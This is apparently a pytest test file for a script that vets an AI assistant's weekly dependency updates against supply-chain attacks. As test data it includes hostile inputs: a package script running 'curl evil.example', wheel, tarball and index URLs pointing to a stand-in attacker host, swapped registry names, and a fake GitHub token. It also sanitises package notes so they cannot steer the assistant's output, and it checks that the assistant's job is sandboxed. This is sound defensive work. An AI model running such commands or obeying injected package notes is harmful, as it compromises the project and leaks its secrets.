"""What the weekly update of the libraries changed is checked: a stolen package may have done it."""

import io
import json
import re
import shutil
import subprocess
import urllib.request
from collections.abc import Callable
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest
from dependency_update import (
    DELAY,
    LISTS,
    WRITTEN,
    Move,
    RefusedError,
    check,
    check_chosen,
    check_javascript_lock,
    check_package,
    check_python_lock,
    main,
    plain,
    published,
)

ROOT = Path(__file__).resolve().parents[2]
WORKFLOW = ROOT / ".github" / "workflows" / "dependencies.yml"
SOURCE = "backend/slicebook/services/costs.py"
TEST = "backend/tests/test_costs.py"

Change = Callable[[str, str, str], None]


def _git(*command: str) -> str:
    done = subprocess.run(  # noqa: S603 - our own command
        ["git", *command],  # noqa: S607 - the one of this computer
        capture_output=True,
        text=True,
        check=True,
    )
    return done.stdout.strip()


@pytest.fixture
def base(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> str:
    """A copy of our own lists in a repository, and its first commit."""
    for name in sorted(LISTS | WRITTEN):
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        shutil.copy(ROOT / name, tmp_path / name)
    for name in (SOURCE, TEST, "frontend/.npmrc"):
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / name).write_text("x = 1\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path)
    _git("init", "--quiet")
    for name, value in (("user.name", "x"), ("user.email", "x@example.org")):
        _git("config", name, value)
    # Not the lines of Windows, whatever this computer prefers.
    _git("config", "core.autocrlf", "false")
    _git("add", "-A")
    _git("commit", "--quiet", "--no-gpg-sign", "-m", "first")
    return _git("rev-parse", "HEAD")


@pytest.fixture
def change(base: str) -> Change:
    """Replace something in a file, and put it in the index."""

    def apply(path: str, old: str, new: str) -> None:
        text = Path(path).read_text(encoding="utf-8")
        assert old in text
        Path(path).write_text(text.replace(old, new), encoding="utf-8", newline="\n")
        _git("add", "-A")

    return apply


def _pin(name: str, lock: str = "backend/requirements.lock") -> str:
    found = re.search(rf"^{name}==(\S+)", (ROOT / lock).read_text(encoding="utf-8"), re.MULTILINE)
    assert found
    return found[1]


def _move_everywhere(change: Change, name: str, version: str) -> None:
    for path in ("requirements.txt", "requirements.lock", "requirements-dev.lock"):
        change(f"backend/{path}", f"{name}=={_pin(name)}", f"{name}=={version}")


def _answer(**fields: object) -> str:
    usual = {"status": "updated", "summary": "Fine.", "updated": [], "left": [], "look": []}
    return json.dumps(usual | fields)


def test_what_moved_is_read_in_the_files(base: str, change: Change) -> None:
    """A library of the server, one of the interface, and a tool that nobody chose."""
    _move_everywhere(change, "fastapi", "999.1.0")
    lock = json.loads(Path("frontend/package-lock.json").read_text(encoding="utf-8"))["packages"]
    for name in ("vue-router", "minimatch"):
        version = lock[f"node_modules/{name}"]["version"]
        for text in (
            f'"version": "{version}",\n      "resolved": "https://registry.npmjs.org/{name}/',
            f"/{name}/-/{name}-{version}.tgz",
        ):
            change("frontend/package-lock.json", text, text.replace(version, "999.2.0"))
    paths, found = check(base)
    assert len(paths) == 4
    assert [(move.name, move.place, move.after, move.chosen, move.python) for move in found] == [
        ("fastapi", "server", ("999.1.0",), True, True),
        ("minimatch", "tools", ("999.2.0",), False, False),
        ("vue-router", "interface", ("999.2.0",), True, False),
    ]
    assert found[0].before == (_pin("fastapi"),)
    assert not any(move.back for move in found)


def test_an_older_version_is_seen(base: str, change: Change) -> None:
    """Numbers are compared, and not letters: 0.9 is before 0.168."""
    _move_everywhere(change, "fastapi", "0.9.0")
    assert [move.back for move in check(base)[1]] == [True]


def test_nothing_changed(base: str) -> None:
    """The files of today are as the script wants them."""
    assert check(base) == ([], [])
    for name in LISTS:
        text = (ROOT / name).read_text(encoding="utf-8")
        if name.endswith("package-lock.json"):
            check_javascript_lock(text)
        elif name.endswith(".lock"):
            check_python_lock(text)
        elif name.endswith(".json"):
            check_package(text, text)
        else:
            check_chosen(text, text)


@pytest.mark.parametrize(
    "path",
    [TEST, "frontend/.npmrc", ".github/workflows/ci.yml", "Dockerfile", "frontend/vite.config.ts"],
)
def test_other_files_stay_as_they_are(base: str, path: str) -> None:
    """Tests judge the update, and the others run on our computers or hold secrets."""
    Path(path).parent.mkdir(parents=True, exist_ok=True)
    Path(path).write_text("y = 2\n", encoding="utf-8")
    _git("add", "-A")
    with pytest.raises(RefusedError, match="no reason to touch"):
        check(base)


def test_code_may_change_but_not_appear(base: str, change: Change) -> None:
    """A line for a library that changed its ways, and no new file nor link."""
    change(SOURCE, "1", "2")
    assert check(base) == ([SOURCE], [])
    Path("backend/slicebook/new.py").write_text("x = 1\n", encoding="utf-8")
    _git("add", "-A")
    with pytest.raises(RefusedError, match="added"):
        check(base)
    _git("reset", "--quiet", "--hard", base)
    # As git writes a link, on every system.
    _git("update-index", "--cacheinfo", f"120000,{_git('hash-object', SOURCE)},{SOURCE}")
    with pytest.raises(RefusedError, match="not of the same kind"):
        check(base)
    _git("reset", "--quiet", "--hard", base)
    _git("rm", "--quiet", SOURCE)
    with pytest.raises(RefusedError, match="removed"):
        check(base)


@pytest.mark.parametrize(
    ("before", "after"),
    [
        ("a==1.0\n", "a==1.0\nb==1.0\n"),
        ("a==1.0\n", "b==1.0\n"),
        ("a==1.0\n", "a>=1.0\n"),
        ("a==1.0\n", "a @ https://evil.example/a.whl\n"),
        ("a==1.0\n", "--index-url https://evil.example\na==1.0\n"),
        ("a==1.0\n", "a==1.0 --no-binary\n"),
    ],
)
def test_a_list_of_python_keeps_its_lines(before: str, after: str) -> None:
    """Only the versions move."""
    check_chosen("a==1.0; sys_platform != 'win32'\n", "a==2.1rc1; sys_platform != 'win32'\n")
    with pytest.raises(RefusedError):
        check_chosen(before, after)


@pytest.mark.parametrize(
    "after",
    [
        {"scripts": {"test": "curl evil.example"}},
        {"scripts": {"test": "x"}, "bin": "x"},
        {"dependencies": {"a": "^1.0.0", "b": "^1.0.0"}},
        {"dependencies": {"3b": "^1.0.0"}},
        {"dependencies": {"a": "*"}},
        {"dependencies": {"a": "https://evil.example/a.tgz"}},
        {"dependencies": {"a": "npm:b@^1.0.0"}},
        {"dependencies": {"a": "~1.0.0"}},
        {"overrides": {"c": "^1.0.0"}},
    ],
)
def test_a_list_of_javascript_keeps_its_lines(after: dict[str, object]) -> None:
    """Neither a library that nobody chose, nor a command."""
    usual = {"scripts": {"test": "x"}, "dependencies": {"a": "^1.0.0"}}
    check_package(json.dumps(usual), json.dumps(usual | {"dependencies": {"a": "^2.3.4-rc.1"}}))
    with pytest.raises(RefusedError):
        check_package(json.dumps(usual), json.dumps(usual | after))
    numbers = [json.dumps({"dependencies": {f"{first}b": "^1.0.0"}}) for first in (3, 4)]
    with pytest.raises(RefusedError):
        check_package(*numbers)


@pytest.mark.parametrize(
    "line",
    [
        "--index-url https://evil.example",
        "a @ https://evil.example/a.whl",
        "a==1.0 --config-settings=x",
        "    --hash=md5:00",
        "-e .",
    ],
)
def test_a_lock_of_python_holds_packages_only(line: str) -> None:
    """pip obeys the options that such a file gives."""
    good = (
        f"# By uv\na==1.0 ; sys_platform != 'win32' \\\n    --hash=sha256:{'0' * 64}\n    # via b\n"
    )
    check_python_lock(good)
    with pytest.raises(RefusedError):
        check_python_lock(good + line + "\n")


@pytest.mark.parametrize(
    "wrong",
    [
        {"resolved": "https://evil.example/a/-/a-1.0.0.tgz"},
        {"resolved": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz"},
        {"resolved": "https://registry.npmjs.org/a/-/a-0.9.0.tgz"},
        {"resolved": None},
        {"integrity": "sha1-x"},
        {"name": "evil"},
        {"version": "1.0.0 | @someone"},
    ],
)
def test_a_lock_of_javascript_says_where_packages_come_from(wrong: dict[str, object]) -> None:
    """npm downloads what the address says, whatever the name is."""
    address = "https://registry.npmjs.org/@x/a/-/a-1.0.0.tgz"
    good = {"version": "1.0.0", "resolved": address, "integrity": "sha512-x"}
    check_javascript_lock(json.dumps({"packages": {"": {}, "node_modules/@x/a": good}}))
    good["resolved"] = "https://registry.npmjs.org/a/-/a-1.0.0.tgz"
    with pytest.raises(RefusedError):
        check_javascript_lock(
            json.dumps({"packages": {"node_modules/b/node_modules/a": good | wrong}})
        )


@pytest.mark.parametrize("text", ["{", "[]", '{"packages": 3}', '{"packages": {"a": 3}}'])
def test_a_list_that_cannot_be_read_is_refused(base: str, text: str) -> None:
    """And not a stack trace, which would show what is in it."""
    Path("e2e/package-lock.json").write_text(text, encoding="utf-8")
    _git("add", "-A")
    with pytest.raises(RefusedError, match="cannot be read"):
        check(base)


def test_a_secret_is_not_published(base: str, change: Change) -> None:
    """Neither in a file, nor in what the assistant says."""
    change(SOURCE, "1", "'ghp_" + "a" * 36 + "'")
    with pytest.raises(RefusedError, match="secret"):
        check(base)


@pytest.mark.parametrize(
    ("text", "shown"),
    [
        ("Faster, and `Depends()` is as before.", "Faster, and `Depends()` is as before."),
        ("See https://evil.example/x now", "See `https://evil.example/x` now"),
        ("[here](https://evil.example)", "`[here](https://evil.example)`"),
        ("[here](evil.example)", r"\[here\](evil.example)"),
        ("Thanks @someone, a@b.example", "Thanks `@someone,` `a@b.example`"),
        ("fixes #12 and x/y#3 in deadbee1", "fixes `#12` and `x/y#3` in `deadbee1`"),
        ("<img src=x> a|b _c_", r"\<img src=x\> a\|b \_c\_"),
        ("`a``@x`` b", r"`a` `@x`\` b"),
        ("two\n\n# lines\u202e", r"two \# lines"),
        ("`", r"\`"),
        ("&#64;someone", "`&#64;someone`"),
    ],
)
def test_a_sentence_leads_nowhere(text: str, shown: str) -> None:
    """The notes of a package can tell the assistant what to write."""
    assert plain(text) == shown


def _registry(monkeypatch: pytest.MonkeyPatch, day: datetime) -> list[str]:
    asked: list[str] = []

    def answer(address: str, timeout: int) -> io.BytesIO:
        asked.append(address)
        if "gone" in address:
            raise OSError("no such package")
        when = day.isoformat()
        about = {"urls": [{"upload_time_iso_8601": when}], "time": {"2.0": when}}
        return io.BytesIO(json.dumps(about).encode())

    monkeypatch.setattr(urllib.request, "urlopen", answer)
    return asked


def test_the_day_comes_from_the_registry(monkeypatch: pytest.MonkeyPatch) -> None:
    """And it is unknown when the registry does not answer: the rest is worth reading."""
    day = datetime(2026, 12, 1, tzinfo=UTC)
    asked = _registry(monkeypatch, day)
    python, script = (
        Move("@x/a", "tools", ("1.0",), ("2.0",), True, kind) for kind in (True, False)
    )
    assert published(python) == published(script) == day.date()
    assert asked == ["https://pypi.org/pypi/%40x/a/2.0/json", "https://registry.npmjs.org/@x%2Fa"]
    assert published(Move("gone", "tools", ("1.0",), ("2.0",), True, True)) is None
    assert published(Move("a", "tools", ("1.0",), (), True, True)) is None


def test_a_pull_request_is_written(
    base: str, change: Change, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """What moved comes from the files. What is young, new or goes back is plain to see."""
    now = datetime.now(UTC)
    _registry(monkeypatch, now - timedelta(days=1))
    _move_everywhere(change, "fastapi", "0.9.0")
    lock = "backend/requirements-dev.lock"
    change(lock, f"pytest=={_pin('pytest', lock)}", "pytest-other==1.0")
    change(SOURCE, "1", "2")
    monkeypatch.setenv(
        "RESULT",
        _answer(
            summary="Two. @someone",
            updated=[{"name": "fastapi", "text": "Faster."}, {"name": "a b", "text": "#1"}],
            left=[{"name": "pillow", "text": "By hand."}],
            look=["The list of prints."],
        ),
    )
    assert main(base, "page.md") == 0
    assert capsys.readouterr().out == f"chore(deps): update 2 libraries, {now.date()}\n"
    text = Path("page.md").read_text(encoding="utf-8")
    young = f"**{now.date() - timedelta(days=1)}, less than {DELAY} days ago**"
    old = _pin("fastapi")
    assert f"| `fastapi` | server | `{old}` | `0.9.0` **(goes back)** | {young} |" in text
    assert "| `pytest-other` | tools | new | `1.0` |" in text
    assert re.search(r"\| `pytest` \| tools \| `\S+` \| gone \|  \|", text)
    assert f"## Code that changed, to read first\n\n- `{SOURCE}`\n" in text
    assert "Two. `@someone`" in text
    assert "- `fastapi`: Faster.\n- a b: `#1`\n" in text
    assert "## Left as they are\n\n- `pillow`: By hand.\n" in text
    assert "## To look at\n\n- The list of prints.\n" in text
    # Without an answer, only what moved: this is how the assistant looks at its own work.
    assert main(base) == 0
    assert f"server fastapi {old} -> 0.9.0\n" in capsys.readouterr().out


def test_an_issue_is_written(
    base: str, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """When someone has to choose, and nothing moved."""
    left = [{"name": "pillow", "text": "Take the flaw back in the audit."}]
    monkeypatch.setenv("RESULT", _answer(status="stuck", left=left))
    assert main(base, "page.md") == 0
    assert capsys.readouterr().out == "The weekly update of the libraries needs a hand\n"
    text = Path("page.md").read_text(encoding="utf-8")
    assert "- `pillow`: Take the flaw back in the audit." in text
    assert "What moved" not in text


@pytest.mark.parametrize(
    "result",
    [
        "",
        "{}",
        "[]",
        _answer(status="merged"),
        _answer(look="x"),
        _answer(updated=["x"]),
        _answer(status="stuck", summary="ghp_" + "a" * 36),
        # It says that something moved, and nothing did.
        _answer(),
    ],
)
def test_an_answer_of_another_shape_is_refused(
    base: str, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str], result: str
) -> None:
    """Nothing is written, and the logs do not say what it was."""
    monkeypatch.setenv("RESULT", result)
    assert main(base, "page.md") == 1
    assert not Path("page.md").exists()
    said = capsys.readouterr()
    assert said.out == ""
    assert said.err.startswith("::error::Refused: ")
    assert "ghp_" not in said.err


def test_a_commit_that_is_not_there(base: str, capsys: pytest.CaptureFixture[str]) -> None:
    """git says no, and the script too."""
    assert main("0" * 40) == 1
    assert "git diff failed" in capsys.readouterr().err


def test_the_assistant_cannot_publish() -> None:
    """What it installs may take its place: the key of the bot is in the other job."""
    text = WORKFLOW.read_text(encoding="utf-8")
    before, update, publish = re.split(r"^  (?:update|publish):$", text, flags=re.MULTILINE)
    assert "permissions: {}" in before
    assert "BOT_" not in update
    assert "write" not in "".join(re.findall(r"^    permissions:\n((?:      .+\n)+)", update, re.M))
    # A command reaches the hosts of the assistant too, and no other.
    settings = re.search(r"settings: \|\n(.+?)\n          \w", update, re.DOTALL)
    assert settings
    sandbox = json.loads(settings[1])["sandbox"]
    assert sandbox["enabled"] and sandbox["failIfUnavailable"]
    assert not sandbox["allowUnsandboxedCommands"]
    assert sandbox["network"]["strictAllowlist"]
    fetched = set(re.findall(r"WebFetch\(domain:([^)]+)\)", update))
    assert fetched and fetched <= set(sandbox["network"]["allowedDomains"])
    # No assistant next to the key, nor anything of what was installed.
    assert "BOT_PRIVATE_KEY" in publish
    assert not re.search(r"claude-code-action|CLAUDE_CODE|\bnpm\b|\bpip\b|requirements", publish)
    # The script that judges is the one of `main`, set aside before the changes arrive.
    assert publish.index("cp scripts/dependency_update.py") < publish.index("git apply")
    assert publish.index('check.py" "$GITHUB_SHA') < publish.index("create-github-app-token")


def test_the_libraries_have_one_robot_only() -> None:
    """Dependabot would open its own pull requests, which leave the lock files of Python behind."""
    text = (ROOT / ".github" / "dependabot.yml").read_text(encoding="utf-8")
    assert re.findall(r"package-ecosystem: (\S+)", text) == ["github-actions", "docker"]


def test_versions_wait_as_long_everywhere() -> None:
    """In what uv and npm are told, and in what the pull request says."""
    text = WORKFLOW.read_text(encoding="utf-8")
    assert re.findall(r'"UV_EXCLUDE_NEWER": "(\d+) days"', text) == [str(DELAY)]
    assert re.findall(r'"npm_config_min_release_age": "(\d+)"', text) == [str(DELAY)]
